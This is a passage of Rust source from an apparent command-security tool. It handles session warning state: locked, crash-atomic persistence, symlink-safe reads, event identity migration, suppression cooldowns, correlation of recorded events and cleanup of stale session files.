        None => return SessionWarnings::new(session_id),
    };

    let bytes = match crate::util::read_text_no_follow_capped(&path, SESSION_FILE_READ_CAP) {
        Ok(b) => b,
        // Missing is the normal "no session yet" (silent).
        Err(crate::util::OpenRegularError::NotFound) => return SessionWarnings::new(session_id),
        // A symlink / FIFO / device / oversized / unreadable file: never block, never
        // read a foreign inode; degrade to a fresh accumulator with a diagnostic.
        Err(_) => {
            crate::audit::audit_diagnostic(format!(
                "tirith: session: refusing non-regular, oversized, or unreadable {}; using fresh state",
                path.display()
            ));
            return SessionWarnings::new(session_id);
        }
    };
    if bytes.is_empty() {
        return SessionWarnings::new(session_id);
    }
    let mut session = serde_json::from_slice::<SessionWarnings>(&bytes).unwrap_or_else(|e| {
        crate::audit::audit_diagnostic(format!(
            "tirith: session: corrupt state for '{session_id}': {e}; resetting"
        ));
        SessionWarnings::new(session_id)
    });
    migrate_typed_event_identities(&mut session);
    session
}

/// Assign stable identities to legacy typed events without colliding with
/// already-migrated/new sequences. Runs only while the caller owns a private
/// value or the stable session lock.
pub(crate) fn migrate_typed_event_identities(session: &mut SessionWarnings) {
    let mut used_sequences = std::collections::HashSet::new();
    let mut max_sequence = 0u64;
    for event in &mut session.typed_events {
        if event.sequence == 0 || !used_sequences.insert(event.sequence) {
            event.sequence = 0;
        } else {
            max_sequence = max_sequence.max(event.sequence);
        }
    }

    let mut used_ids = std::collections::HashSet::new();

    let mut next = max_sequence.checked_add(1).unwrap_or(0);
    for event in &mut session.typed_events {
        if event.sequence == 0 {
            if next == 0 {
                // Leave the legacy sentinel in place. Strict authorization will
                // reject exhausted state; best-effort presentation must never
                // wrap a supposedly monotonic security sequence back to one.
                continue;
            }
            event.migrate_legacy_identity(&session.session_id, next);
            used_sequences.insert(event.sequence);
            next = next.checked_add(1).unwrap_or(0);
        } else if event.event_id.is_empty() {
            event.migrate_legacy_identity(&session.session_id, event.sequence);
        }
        if !event.event_id.is_empty() && used_ids.contains(&event.event_id) {
            let mut replacement = None;
            for collision in 1..=used_ids.len().saturating_add(1) {
                // Sequence and bounded ordinal are already unique, non-secret
                // state. Do not hash the colliding attacker-controlled id: a
                // digest would preserve an offline oracle after raw text was
                // projected away.
                let candidate = format!("legacy-event-{}-collision-{collision}", event.sequence);
                if !used_ids.contains(&candidate) {
                    replacement = Some(candidate);
                    break;
                }
            }
            match replacement {
                Some(candidate) => {
                    event.event_id = candidate;
                }
                None => {
                    event.event_id.clear();
                }
            }
        }
        if !event.event_id.is_empty() {
            used_ids.insert(event.event_id.clone());
        }
    }
    if next != 0 {
        session.next_typed_event_sequence = session.next_typed_event_sequence.max(next).max(1);
    }
}

/// Find a non-zero sequence in at most `used.len() + 1` probes. Wrapping after
/// `u64::MAX` is safe because a finite in-memory ring cannot occupy the entire
/// sequence space; the bound prevents hostile state from causing an infinite
/// loop.
fn next_free_typed_sequence(used: &std::collections::HashSet<u64>, start: u64) -> Option<u64> {
    let mut candidate = start.max(1);
    for _ in 0..=used.len() {
        if !used.contains(&candidate) {
            return Some(candidate);
        }
        candidate = candidate.checked_add(1)?;
    }
    None
}

fn assign_typed_event_identity(
    session: &mut SessionWarnings,
    event: &mut crate::event_buffer::TypedEvent,
) -> bool {
    migrate_typed_event_identities(session);
    let used: std::collections::HashSet<u64> = session
        .typed_events
        .iter()
        .map(|existing| existing.sequence)
        .collect();
    let Some(sequence) = next_free_typed_sequence(&used, session.next_typed_event_sequence) else {
        return false;
    };
    event.sequence = sequence;
    if event.event_id.is_empty()
        || session
            .typed_events
            .iter()
            .any(|existing| existing.event_id == event.event_id)
    {
        event.event_id.clear();
        event.migrate_legacy_identity(&session.session_id, sequence);
    }
    let Some(next) = sequence.checked_add(1) else {
        return false;
    };
    session.next_typed_event_sequence = next;
    true
}

/// W6 — per-rule suppression cooldown, session-backed so one-shot CLI / hook
/// processes share the window. Returns `true` if `rule_id` (optionally scoped to
/// `target`) is CURRENTLY within its cooldown, meaning the caller should collapse
/// the finding into a rollup rather than surfacing it again; otherwise it starts
/// a fresh cooldown and returns `false`. A suppressed hit is never dropped
/// silently: it emits a compact `finding_suppressed` audit rollup.
///
/// CALL SITE (W6): this is wired at the `tirith check` DISPLAY path
/// (`crate::cli::check` → `build_display_verdict`), which collapses repeated Warn
/// / WarnAck findings in the user-facing `write_human` output only. It is strictly
/// an output/UX-layer change: it NEVER suppresses an `Action::Block` (only
/// findings that, classified alone, map to Warn/WarnAck are candidates), never
/// feeds back into detection, and never alters the verdict, exit code, audit log,
/// approval/ack files, or session accounting. The `finding_suppressed`
/// audit-rollup contract (the "never dropped silently" guarantee) is exercised
/// end-to-end by `suppress_check_emits_finding_suppressed_rollup`.
pub fn suppress_check(
    session_id: &str,
    rule_id: &str,
    target: Option<&str>,
    cooldown_secs: u64,
) -> bool {
    let key = crate::suppression::cooldown_key(rule_id, target);
    let now = Timestamp::now();
    let mut suppressed = false;
    with_session_locked(session_id, |sw| {
        suppressed = check_cooldown(&mut sw.cooldowns, &key, now, cooldown_secs);
    });
    if suppressed {
        crate::audit::log_hook_event(
            "suppression",
            "cooldown",
            "finding_suppressed",
            None,
            Some(&format!("rule_id={rule_id}")),
        );
    }
    suppressed
}

fn check_cooldown(
    cooldowns: &mut BTreeMap<String, String>,
    key: &str,
    now: Timestamp,
    cooldown_secs: u64,
) -> bool {
    let now_text = utc::rfc3339(now);
    // Prune every expired key to bound the cost of long-lived sessions.
    // An expiry equal to the current instant starts a fresh cooldown.
    cooldowns.retain(|_, exp| exp.as_str() > now_text.as_str());
    if crate::suppression::is_suppressed(cooldowns, key, &now_text) {
        return true;
    }

    // Clamp to the existing ~136-year limit before casting so large inputs
    // cannot wrap negative and put the expiry in the past.
    let cooldown = SignedDuration::from_secs(cooldown_secs.min(u32::MAX as u64) as i64);
    let expires = now.checked_add(cooldown).unwrap_or(Timestamp::MAX);
    crate::suppression::record(cooldowns, key, utc::rfc3339(expires));
    false
}

/// Record warning findings (thin wrapper around `record_outcome`, no hidden
/// findings).
pub fn record_warning(session_id: &str, findings: &[&Finding], cmd: &str, dlp_patterns: &[String]) {
    record_outcome(session_id, findings, &[], cmd, dlp_patterns);
}

/// Record warning + hidden findings into the session accumulator. Hidden
/// findings are full `Finding` refs (not counts) so event details can be stored
/// for `tirith warnings --hidden`. Atomic via [`with_session_locked`]; never
/// panics or alters the verdict on I/O failure.
pub fn record_outcome(
    session_id: &str,
    warn_findings: &[&Finding],
    hidden_findings_list: &[&Finding],
    cmd: &str,
    dlp_patterns: &[String],
) {
    record_outcome_with_urls(
        session_id,
        warn_findings,
        hidden_findings_list,
        cmd,
        dlp_patterns,
        &[],
    );
}

/// Record warning identities using URL interpretations from the analyzed command.
/// The raw-only public entry point retains its historical generic semantics.
pub(crate) fn record_outcome_with_urls(
    session_id: &str,
    warn_findings: &[&Finding],
    hidden_findings_list: &[&Finding],
    cmd: &str,
    dlp_patterns: &[String],
    urls: &[crate::extract::ExtractedUrl],
) {
    if warn_findings.is_empty() && hidden_findings_list.is_empty() {
        return;
    }

    let hidden_count = hidden_findings_list.len() as u32;
    let hidden_low = hidden_findings_list
        .iter()
        .filter(|f| f.severity == crate::verdict::Severity::Low)
        .count() as u32;
    let hidden_info = hidden_findings_list
        .iter()
        .filter(|f| f.severity == crate::verdict::Severity::Info)
        .count() as u32;

    // Pre-compute redacted command outside the lock to minimise hold time.
    let command_redacted = crate::redact::redact_command_text(cmd, dlp_patterns);
    // repo-0340: redaction strips secrets, not terminal controls. The stored
    // record is printed later by `tirith warnings`, so scrub display-unsafe
    // content BEFORE persisting.
    let command_redacted = crate::mcp::output_filter::sanitize_for_display(&command_redacted);
    let command_redacted = crate::util::truncate_bytes(&command_redacted, 120);
    let now = utc::rfc3339(Timestamp::now());

    // Collect finding data we need so the closure does not borrow the slices.
    struct FindingData {
        rule_id: String,
        severity: String,
        title: String,
        domains: Vec<String>,
    }
    let finding_data: Vec<FindingData> = warn_findings
        .iter()
        .map(|f| FindingData {
            rule_id: f.rule_id.to_string(),
            severity: f.severity.to_string(),
            // repo-0340: a repo-controlled custom-rule title can carry ESC/OSC.
            title: crate::util::truncate_bytes(
                &crate::mcp::output_filter::sanitize_for_display(&f.title),
                120,
            ),
            domains: extract_domains_from_evidence_with_urls(&f.evidence, urls),
        })
        .collect();

    // Collect hidden finding data for HiddenEvent storage.
    let hidden_data: Vec<FindingData> = hidden_findings_list
        .iter()
        .map(|f| FindingData {
            rule_id: f.rule_id.to_string(),
            severity: f.severity.to_string(),
            title: crate::util::truncate_bytes(
                &crate::mcp::output_filter::sanitize_for_display(&f.title),
                120,
            ),
            domains: Vec::new(), // not needed for hidden events
        })
        .collect();

    with_session_locked(session_id, |session| {
        session.hidden_findings = session.hidden_findings.saturating_add(hidden_count);
        session.hidden_low = session.hidden_low.saturating_add(hidden_low);
        session.hidden_info = session.hidden_info.saturating_add(hidden_info);

        for fd in &finding_data {
            let event = WarningEvent {
                timestamp: now.clone(),
                rule_id: fd.rule_id.clone(),
                severity: fd.severity.clone(),
                title: fd.title.clone(),
                command_redacted: command_redacted.clone(),
                domains: fd.domains.clone(),
            };
            session.events.push_back(event);
            session.total_warnings = session.total_warnings.saturating_add(1);
        }

        for hd in &hidden_data {
            session.hidden_events.push_back(HiddenEvent {
                timestamp: now.clone(),
                rule_id: hd.rule_id.clone(),
                severity: hd.severity.clone(),
                title: hd.title.clone(),
                command_redacted: command_redacted.clone(),
            });
        }

        while session.events.len() > MAX_EVENTS {
            session.events.pop_front();
        }
        while session.hidden_events.len() > MAX_HIDDEN_EVENTS {
            session.hidden_events.pop_front();
        }
    });
}

/// Record escalation events. Called from `post_process_verdict` after an
/// escalation upgrades the action; separate from `record_outcome` because
/// escalated `Action::Block`s skip the Warn/WarnAck recording gate.
pub fn record_escalation_event(session_id: &str, hits: &[crate::escalation::EscalationHit]) {
    if hits.is_empty() {
        return;
    }

    let now = utc::rfc3339(Timestamp::now());

    with_session_locked(session_id, |session| {
        for hit in hits {
            session.escalation_events.push_back(EscalationEvent {
                timestamp: now.clone(),
                rule_id: hit.rule_id.clone(),
                domain: hit.domain.clone(),
            });
        }
        while session.escalation_events.len() > MAX_ESCALATION_EVENTS {
            session.escalation_events.pop_front();
        }
    });
}

/// W7: append a typed event to the session's correlation ring. Production callers
/// should prefer [`record_executed_typed_events`] so events are appended only after
/// execution is confirmed. This single-event helper remains for focused recorders
/// and compatibility. Best-effort and off the hot path; the ring is capped to
/// [`MAX_TYPED_EVENTS`] (oldest dropped first).
pub fn record_typed_event(session_id: &str, mut event: crate::event_buffer::TypedEvent) {
    with_session_locked(session_id, move |session| {
        if !assign_typed_event_identity(session, &mut event) {
            return;
        }
        session.typed_events.push_back(event);
        while session.typed_events.len() > MAX_TYPED_EVENTS {
            session.typed_events.pop_front();
        }
    });
}

/// W7: correlate the persisted ring plus `provisional_events` without persisting
/// those events or changing presentation de-duplication state.
///
/// This is the enforcement-time view used before a caller knows whether the
/// current command will execute. Every match involving that command is returned,
/// even on a retry: [`SessionWarnings::surfaced_correlations`]
/// is a presentation/accounting de-duplication mechanism and must never suppress
/// a blocking decision. The session lock keeps this read consistent with a
/// concurrent confirmed-execution append. A legacy timestamp outside the
/// supported range adds an `AnalysisIncomplete` refusal alongside any
/// independently established correlations; it never supplies a window time.
pub fn correlate_session_with_provisional(
    session_id: &str,
    provisional_events: &[crate::event_buffer::TypedEvent],
) -> Vec<crate::event_buffer::CorrelationHit> {
    if provisional_events.is_empty() {
        return Vec::new();
    }

    let now = Timestamp::now();
    with_session_locked_result(session_id, false, |session, times| {
        let mut hits = crate::event_buffer::correlate_with_history(
            session.typed_events.iter(),
            provisional_events,
            now,
        );
        if times == SessionTimes::Unsupported {
            hits.push(crate::event_buffer::CorrelationHit::unsupported_session_time());
        }
        hits
    })
    .unwrap_or_default()
}

/// W7: commit typed events only after the caller has confirmed that the command
/// executed. The append, correlation presentation marker, and corresponding
/// warning event are one locked, crash-atomic session mutation.
///
/// Enforcement does not depend on the fresh-hit result here: it already ran via
/// [`correlate_session_with_provisional`]. This mutation only records confirmed
/// history and de-duplicates later presentation/accounting of the same sequence.
#[cfg(test)]
pub(crate) fn record_executed_typed_events(
    session_id: &str,
    mut events: Vec<crate::event_buffer::TypedEvent>,
    cmd: &str,
    policy: &crate::policy::Policy,
    dlp_patterns: &[String],
) {
    if events.is_empty() {
        return;
    }

    let now = utc::rfc3339(Timestamp::now());
    let command_redacted = crate::redact::redact_command_text(cmd, dlp_patterns);
    // repo-0340: strip terminal controls before persisting.
    let command_redacted = crate::mcp::output_filter::sanitize_for_display(&command_redacted);
    let command_redacted = crate::util::truncate_bytes(&command_redacted, 120);
    with_session_locked(session_id, move |session| {
        for mut event in events.drain(..) {
            if !assign_typed_event_identity(session, &mut event) {
                return;
            }
            session.typed_events.push_back(event);
        }
        while session.typed_events.len() > MAX_TYPED_EVENTS {
            session.typed_events.pop_front();
        }
        record_fresh_correlation_warnings(session, &now, &command_redacted, policy);
    });
}

/// W7: run cross-event correlation over the session's typed-event ring as of
/// now, returning only hits NOT already surfaced this session.
///
/// Because the typed-event ring is never drained, a single recorded sequence
/// stays correlatable on every subsequent command until it falls out of its
/// window. To avoid re-emitting the same CRITICAL hit on each command, every
/// returned hit's [`signature`](crate::event_buffer::CorrelationHit::signature)
/// (rule id + triggering-event timestamps) is recorded in the session's
/// `surfaced_correlations` marker under the lock; a hit whose signature is
/// already present is filtered out.
///
/// ATOMICITY: for each fresh hit, the de-dup signature AND the corresponding
/// [`WarningEvent`] are persisted in the SAME locked mutation, before the lock is
/// released. The signature marks the hit "already surfaced"; the `WarningEvent`
/// is what `tirith warnings` and repeat-count logic read. Splitting these across
/// two writes (the previous design) risked marking a hit surfaced while a second,
/// best-effort write of its `WarningEvent` failed or never ran (process exit) —
/// permanently dropping the first hit from `tirith warnings`. Doing both under one
/// lock makes that impossible: either both land or neither does (a write failure
/// leaves the whole session record unchanged, so the hit re-surfaces next time).
///
/// The post-override severity (the same value the verdict path applies via
/// `policy.severity_override`) is persisted, so `tirith warnings` never disagrees
/// with the verdict when a `severity_overrides` lever remapped a correlation rule.
/// `cmd` is redacted + truncated OUTSIDE the lock to keep hold time short.
/// Best-effort overall: if the single write fails, no marker is persisted, so at
/// worst a hit re-surfaces rather than being lost.
pub fn correlate_session(
    session_id: &str,
    cmd: &str,
    policy: &crate::policy::Policy,
    dlp_patterns: &[String],
) -> Vec<crate::event_buffer::CorrelationHit> {
    let now = utc::rfc3339(Timestamp::now());
    // Redact + truncate the command once, outside the lock, to minimise hold time
    // (mirrors `record_outcome`); it is identical for every hit this call surfaces.
    let command_redacted = crate::redact::redact_command_text(cmd, dlp_patterns);
    // repo-0340: strip terminal controls before persisting.
    let command_redacted = crate::mcp::output_filter::sanitize_for_display(&command_redacted);
    let command_redacted = crate::util::truncate_bytes(&command_redacted, 120);
    with_session_locked_result(session_id, true, |session, _| {
        record_fresh_correlation_warnings(session, &now, &command_redacted, policy)
    })
    .unwrap_or_default()
}

/// Correlate the persisted ring and atomically record only fresh presentation /
/// accounting entries. The complete hit set remains available to the provisional
/// enforcement path above; this helper intentionally returns only fresh hits for
/// the legacy `correlate_session` API.
fn record_fresh_correlation_warnings(
    session: &mut SessionWarnings,
    now: &str,
    command_redacted: &str,
    policy: &crate::policy::Policy,
) -> Vec<crate::event_buffer::CorrelationHit> {
    let events: Vec<crate::event_buffer::TypedEvent> =
        session.typed_events.iter().cloned().collect();
    let already: std::collections::HashSet<&str> = session
        .surfaced_correlations
        .iter()
        .map(|s| s.as_str())
        .collect();
    let hits = crate::event_buffer::correlate(&events, now);
    let new_hits: Vec<crate::event_buffer::CorrelationHit> = hits
        .into_iter()
        .filter(|h| !already.contains(h.signature.as_str()))
        .collect();
    drop(already);

    for hit in &new_hits {
        session
            .surfaced_correlations
            .push_back(hit.signature.clone());
        let severity = policy
            .severity_override(&hit.rule_id)
            .unwrap_or(hit.severity);
        session.events.push_back(WarningEvent {
            timestamp: now.to_string(),
            rule_id: hit.rule_id.to_string(),
            severity: severity.to_string(),
            title: crate::util::truncate_bytes(&hit.title, 120),
            command_redacted: command_redacted.to_string(),
            domains: Vec::new(),
        });
        session.total_warnings = session.total_warnings.saturating_add(1);
    }

    // Expire presentation markers in lockstep with the persisted event window.
    // Only warning/presentation state changed above, so `events` is still the
    // current window. Project it once for the entire marker batch, rather than
    // redoing full event redaction for each of up to 800 retained signatures.
    if !session.surfaced_correlations.is_empty() {
        let live_events = crate::event_buffer::LiveCorrelationEvents::new(&events);
        session
            .surfaced_correlations
            .retain(|sig| live_events.references_signature(sig));
    }
    while session.surfaced_correlations.len() > MAX_SURFACED_CORRELATIONS {
        session.surfaced_correlations.pop_front();
    }
    while session.events.len() > MAX_EVENTS {
        session.events.pop_front();
    }

    new_hits
}

/// Shared atomic lock-read-modify-write: take an exclusive cross-process lock on a
/// DEDICATED `<session>.json.lock` file, read-or-create state from the session JSON,
/// run `mutate`, then persist the new JSON CRASH-ATOMICALLY (temp file in the same
/// dir, fsync, atomic rename over the session file, best-effort parent-dir fsync),
/// unlock, GC.
///
/// The persist is via temp+rename rather than an in-place `set_len(0)` truncate so a
/// crash / ENOSPC after truncation can never leave the session file empty or
/// partial: the old file stays intact until the rename publishes the fully-written
/// replacement. Because the rename swaps the data file's inode, the serializing lock
/// is taken on a SEPARATE lock file (stable inode) instead of the data file, exactly
/// like the pending store; locking the data file and renaming over it would orphan
/// the lock on the old inode and let a concurrent writer clobber it.
///
/// All I/O is best-effort; failures are logged and never panic. A missing session
/// starts fresh. Existing empty/corrupt state is left byte-for-byte untouched: it
/// may be the legacy security-history source for strict execution-state
/// initialization, so silently repairing it here could erase unknown history and
/// turn a later fail-closed preparation into an authorization.
fn with_session_locked<F>(session_id: &str, mutate: F)
where
    F: FnOnce(&mut SessionWarnings),
{
    let _ = with_session_locked_result(session_id, true, |session, _| mutate(session));
}

/// Locked session access shared by mutations and the provisional read. When
/// `persist` is false, the closure's view is protected by the same lock as writers
/// but no session JSON is replaced; this prevents a check-only command from
/// creating persisted execution history.
fn with_session_locked_result<R, F>(session_id: &str, persist: bool, access: F) -> Option<R>
where
    F: FnOnce(&mut SessionWarnings, SessionTimes) -> R,
{
    if privacy_project_session_id(session_id) != session_id {
        crate::audit::audit_diagnostic(PRIVACY_UNSAFE_SESSION_DIAGNOSTIC);
        return None;
    }
    let path = session_state_path(session_id)?;
    let lock_path = session_lock_path(session_id)?;

    if let Some(parent) = path.parent() {
        // Create sessions/ and, only if THIS call created it, fsync the grandparent
        // so a first-time-created dir entry survives a crash. The helper keys off
        // create_dir's own result, so there is no exists()-then-create TOCTOU.
        if let Err(e) = ensure_private_session_directory(parent) {
            crate::audit::audit_diagnostic(format!(
                "tirith: session: cannot create state dir {}: {e}",
                parent.display()
            ));
            return None;
        }
    }

    // Refuse to follow symlinks at the session file (Unix). The temp+rename writes a
    // brand-new inode, but a planted symlink at `path` would still be read below and
    // (post-rename) replaced; reject it before any read, matching the prior guard.
    #[cfg(unix)]
    {
        match std::fs::symlink_metadata(&path) {
            Ok(meta) if meta.file_type().is_symlink() => {
                crate::audit::audit_diagnostic(format!(
                    "tirith: session: refusing to follow symlink at {}",
                    path.display()
                ));
                return None;
            }
            _ => {}
        }
    }

    // Refuse to follow a symlink at the LOCK file too (Unix), matching the session
    // file's guard above. A symlinked lock path could redirect lock IDENTITY to an
    // attacker-chosen inode, so two writers lock different files and the
    // serialization guarantee for the read/modify/write below is lost.
    #[cfg(unix)]
    {
        match std::fs::symlink_metadata(&lock_path) {
            Ok(meta) if meta.file_type().is_symlink() => {
                crate::audit::audit_diagnostic(format!(
                    "tirith: session: refusing to follow symlink at lock {}",
                    lock_path.display()
                ));
                return None;
            }
            _ => {}
        }
    }

    // Open (creating if needed) and exclusively lock the DEDICATED lock file. The
    // lock (not the data file) serializes the whole read/modify/write so the
    // atomic rename below stays correct.
    let mut lock_opts = OpenOptions::new();
    lock_opts.read(true).write(true).create(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        lock_opts.mode(0o600);
        // No-follow on the final component closes the pre-check -> open TOCTOU: a
        // symlink planted at `lock_path` between the check above and this open is
        // refused atomically by the open itself (ELOOP).
        lock_opts.custom_flags(libc::O_NOFOLLOW);
    }
    let lock_file = match lock_opts.open(&lock_path) {
        Ok(f) => f,
        Err(e) => {
            crate::audit::audit_diagnostic(format!(
                "tirith: session: cannot open lock {}; escalation may be impaired: {e}",
                lock_path.display()
            ));
            return None;
        }
    };
    let locked = lock_file.lock_exclusive().is_ok() || lock_file.try_lock_exclusive().is_ok();
    if !locked {
        crate::audit::audit_diagnostic(format!(
            "tirith: session: cannot lock {}; recording skipped",
            lock_path.display()
        ));
        return None;
    }

    // Read the existing session WHILE holding the lock, via the no-follow + regular-
    // file + size-capped helper. O_NOFOLLOW refuses a symlinked `path`, O_NONBLOCK plus
    // an fstat regular-file check refuses a FIFO / device / socket (so a planted
    // non-regular file cannot block the writer), and the cap bounds the read. A missing
    // file is the normal "fresh session" case; any other refusal skips the mutation
    // (fail closed; the lock is released when this function returns) rather than read or
    // overwrite a foreign / non-regular file.
    let (bytes, existed) = match crate::util::read_text_no_follow_capped(
        &path,
        SESSION_FILE_READ_CAP,
    ) {
        Ok(b) => (b, true),
        Err(crate::util::OpenRegularError::NotFound) => (Vec::new(), false),
        Err(_) => {
            crate::audit::audit_diagnostic(format!(
                "tirith: session: refusing non-regular, oversized, or unreadable {}; recording skipped",
                path.display()
            ));
            return None;
        }
    };
    // Parse the bytes DIRECTLY (serde_json::from_slice), exactly as `load()` does, so
    // invalid UTF-8 is never lossy-decoded to U+FFFD. Unlike the presentation reader,
    // the writer must not reset existing corrupt bytes: strict execution-state
    // initialization treats this JSON as legacy security history and must continue to
    // fail closed until an operator deliberately resets the session.
    let mut session: SessionWarnings = if bytes.is_empty() && !existed {
        SessionWarnings::new(session_id)
    } else if bytes.is_empty() {
        crate::audit::audit_diagnostic(format!(
            "tirith: session: refusing to overwrite empty/corrupt state for '{session_id}'"
        ));
        return None;
    } else {
        match serde_json::from_slice(&bytes) {
            Ok(session) => session,
            Err(error) => {
                crate::audit::audit_diagnostic(format!(
                    "tirith: session: refusing to overwrite corrupt state for '{session_id}': {error}"
                ));
                return None;
            }
        }
    };
    // Before any best-effort writer can publish a normalized copy, require the
    // same legacy snapshot validation used by one-time strict-state import. In
    // particular, duplicate non-zero event sequences/IDs must remain a durable
    // fail-closed signal; migrating them here first would launder semantically
    // corrupt security history into an apparently clean future import.
    let times = match crate::execution_state::validate_session_state(&mut session, session_id) {
        Ok(times) => times,
        Err(error) => {
            crate::audit::audit_diagnostic(format!(
                "tirith: session: refusing to normalize invalid legacy security state for '{session_id}': {error}"
            ));
            return None;
        }
    };
    if !persist {
        // Read only the validated snapshot. The correlator projects its own
        // results; do not normalize or publish an incomplete history.
        return Some(access(&mut session, times));
    }
    if let Err(error) = times.require_supported() {
        crate::audit::audit_diagnostic(format!(
            "tirith: session: refusing to rewrite security state for '{session_id}': {error}"
        ));
        return None;
    }

    let result = access(&mut session, times);
    // The loaded record was projected during deserialization/strict validation,
    // but mutation closures can append fresh attacker-controlled titles,
    // domains, paths, metadata keys/values, and stable ids. Reproject the entire
    // graph after the mutation and before either serialization or debug-capable
    // state can escape this boundary.
    privacy_project_session_state(&mut session);
    if session.session_id != session_id {
        crate::audit::audit_diagnostic(PRIVACY_UNSAFE_SESSION_DIAGNOSTIC);
        let _ = fs2::FileExt::unlock(&lock_file);
        return Some(result);
    }

    let json = match serde_json::to_string(&session) {
        Ok(j) => j,
        Err(e) => {
            crate::audit::audit_diagnostic(format!(
                "tirith: session: failed to serialize warnings: {e}"
            ));
            let _ = fs2::FileExt::unlock(&lock_file);
            // The caller's computed result is still valid even though the
            // best-effort presentation/accounting mutation could not persist.
            // In particular, never turn an enforcement hit into an empty result
            // merely because session serialization failed.
            return Some(result);
        }
    };

    if let Err(e) = write_session_atomic(&path, json.as_bytes()) {
        crate::audit::audit_diagnostic(format!(
            "tirith: session: atomic write failed for {}: {e}",
            path.display()
        ));
    }

    let _ = fs2::FileExt::unlock(&lock_file);

    opportunistic_gc();
    Some(result)
}

/// Crash-atomically replace the session file at `path` with `bytes`: write to a temp
/// file in the SAME directory, fsync it, atomically rename it over `path`, then
/// best-effort fsync the parent directory so the new directory entry is durable.
/// Mirrors the pending store's `save_map`. The caller holds the session lock, so the
/// rename cannot race a concurrent writer.
fn write_session_atomic(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    use tempfile::NamedTempFile;
    let dir = path
        .parent()
        .ok_or_else(|| std::io::Error::other("session path has no parent dir"))?;
    let mut tmp = NamedTempFile::new_in(dir)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = tmp
            .as_file()
            .set_permissions(std::fs::Permissions::from_mode(0o600));
    }
    tmp.write_all(bytes)?;
    // fsync the temp file BEFORE the rename so a crash between write and rename can
    // never publish an empty/partial session: the old file stays until the rename.
    tmp.as_file().sync_all()?;
    tmp.persist(path)
        .map_err(|e: tempfile::PersistError| e.error)?;
    // fsync the parent dir so the rename's new name -> inode entry is crash-durable.
    // The publish already succeeded, so a dir-fsync failure is LOGGED, not propagated
    // (Windows: opening a directory as a File fails, where this helper is a no-op).
    crate::util::fsync_parent_dir_logged(path, "session state write");
    Ok(())
}

/// Extract hostnames from finding evidence.
pub fn extract_domains_from_evidence(evidence: &[Evidence]) -> Vec<String> {
    let mut domains = Vec::new();
    for ev in evidence {
        match ev {
            Evidence::Url { raw } => {
                if let Some(host) = extract_host(raw) {
                    domains.push(host);
                }
            }
            Evidence::HostComparison { raw_host, .. } => {
                domains.push(raw_host.to_lowercase());
            }
            _ => {}
        }
    }
    domains.sort();
    domains.dedup();
    domains
}

/// Extract evidence domains with the already analyzed URL interpretations.
///
/// Raw text alone cannot distinguish curl's DNS authority from another client's
/// numeric IPv4 interpretation. Keep every distinct matching interpretation;
/// equal raw strings can belong to different commands. Evidence absent from the
/// extraction retains the raw-only API's generic behavior. A matched URL with
/// no host does not acquire a new host through a second parser.
pub fn extract_domains_from_evidence_with_urls(
    evidence: &[Evidence],
    urls: &[crate::extract::ExtractedUrl],
) -> Vec<String> {
    let mut domains = Vec::new();
    for ev in evidence {
        match ev {
            Evidence::Url { raw } => {
                let mut matched = false;
                for url in urls
                    .iter()
                    .filter(|url| url.raw == *raw || url.parsed.raw_str() == raw.as_str())
                {
                    matched = true;
                    if let Some(host) = url.parsed.host() {
                        domains.push(host.to_lowercase());
                    }
                }
                if !matched {
                    if let Some(host) = extract_host(raw) {
                        domains.push(host);
                    }
                }
            }
            Evidence::HostComparison { raw_host, .. } => domains.push(raw_host.to_lowercase()),
            _ => {}
        }
    }
    domains.sort();
    domains.dedup();
    domains
}

/// Extract host from a URL string.
fn extract_host(url: &str) -> Option<String> {
    if let Ok(parsed) = url::Url::parse(url) {
        return parsed.host_str().map(|h| h.to_lowercase());
    }
    // Schemeless fallback: first segment before `/`.
    let candidate = url.split('/').next()?;
    if candidate.contains('.') && !candidate.contains(' ') {
        let host = candidate.split(':').next().unwrap_or(candidate);
        return Some(host.to_lowercase());
    }
    None
}

/// Opportunistic garbage collection of stale session files.
///
/// Rate-limited to once per hour via a `.last_gc` marker file in the sessions
/// directory. Uses a 72-hour cutoff for stale sessions.
fn opportunistic_gc() {
    let gc_marker = match crate::policy::state_dir() {
        Some(d) => d.join("sessions").join(".last_gc"),
        None => return,
    };
    if let Ok(meta) = fs::metadata(&gc_marker) {
        if let Ok(modified) = meta.modified() {
            if let Ok(age) = modified.elapsed() {
                if age.as_secs() < 3600 {
                    return;
                }
            }
        }
    }
    // Touch the marker file before running GC (best-effort).
    let _ = fs::write(&gc_marker, "");
    gc_stale_sessions(72);
}

/// Remove session files older than `max_age_hours`.
pub fn gc_stale_sessions(max_age_hours: u64) {
    let state = match crate::policy::state_dir() {
        Some(s) => s,
        None => return,
    };
    let sessions_dir = state.join("sessions");
    let entries = match fs::read_dir(&sessions_dir) {
        Ok(e) => e,
        Err(_) => return,
    };

    let max_age = std::time::Duration::from_secs(max_age_hours.saturating_mul(3600));
    let now = std::time::SystemTime::now();

    let mut session_ids = std::collections::BTreeSet::new();
    for entry in entries.flatten() {
        let Some(name) = entry.file_name().to_str().map(str::to_string) else {
            continue;
        };
        let id = name
            .strip_suffix(".json")
            .or_else(|| name.strip_suffix(".execution"));
        if let Some(id) = id.filter(|id| session_state_path(id).is_some()) {
            session_ids.insert(id.to_string());
        }
    }

    for session_id in session_ids {
        let Some(json_path) = session_state_path(&session_id) else {
            continue;
        };
        let execution_path = sessions_dir.join(format!("{session_id}.execution"));
        let paths = [&json_path, &execution_path];
        let newest = paths
            .iter()
            .filter_map(|path| fs::symlink_metadata(path).ok())
            .filter(|metadata| metadata.is_file())
            .filter_map(|metadata| metadata.modified().ok())
            .max();
        let Some(modified) = newest else { continue };
        if now
            .duration_since(modified)
            .map_or(true, |age| age <= max_age)
        {
            continue;
        }
        let Some(lock_path) = session_lock_path(&session_id) else {
            continue;
        };
        let mut options = OpenOptions::new();
        options.read(true).write(true).create(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt as _;
            options
                .mode(0o600)
                .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC);
        }
        let Ok(lock_file) = options.open(&lock_path) else {
            continue;
        };
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt as _;
            let Ok(metadata) = lock_file.metadata() else {
                continue;
            };
            if !metadata.is_file()
                || metadata.uid() != unsafe { libc::geteuid() }
                || metadata.mode() & 0o077 != 0
            {
                continue;
            }
        }
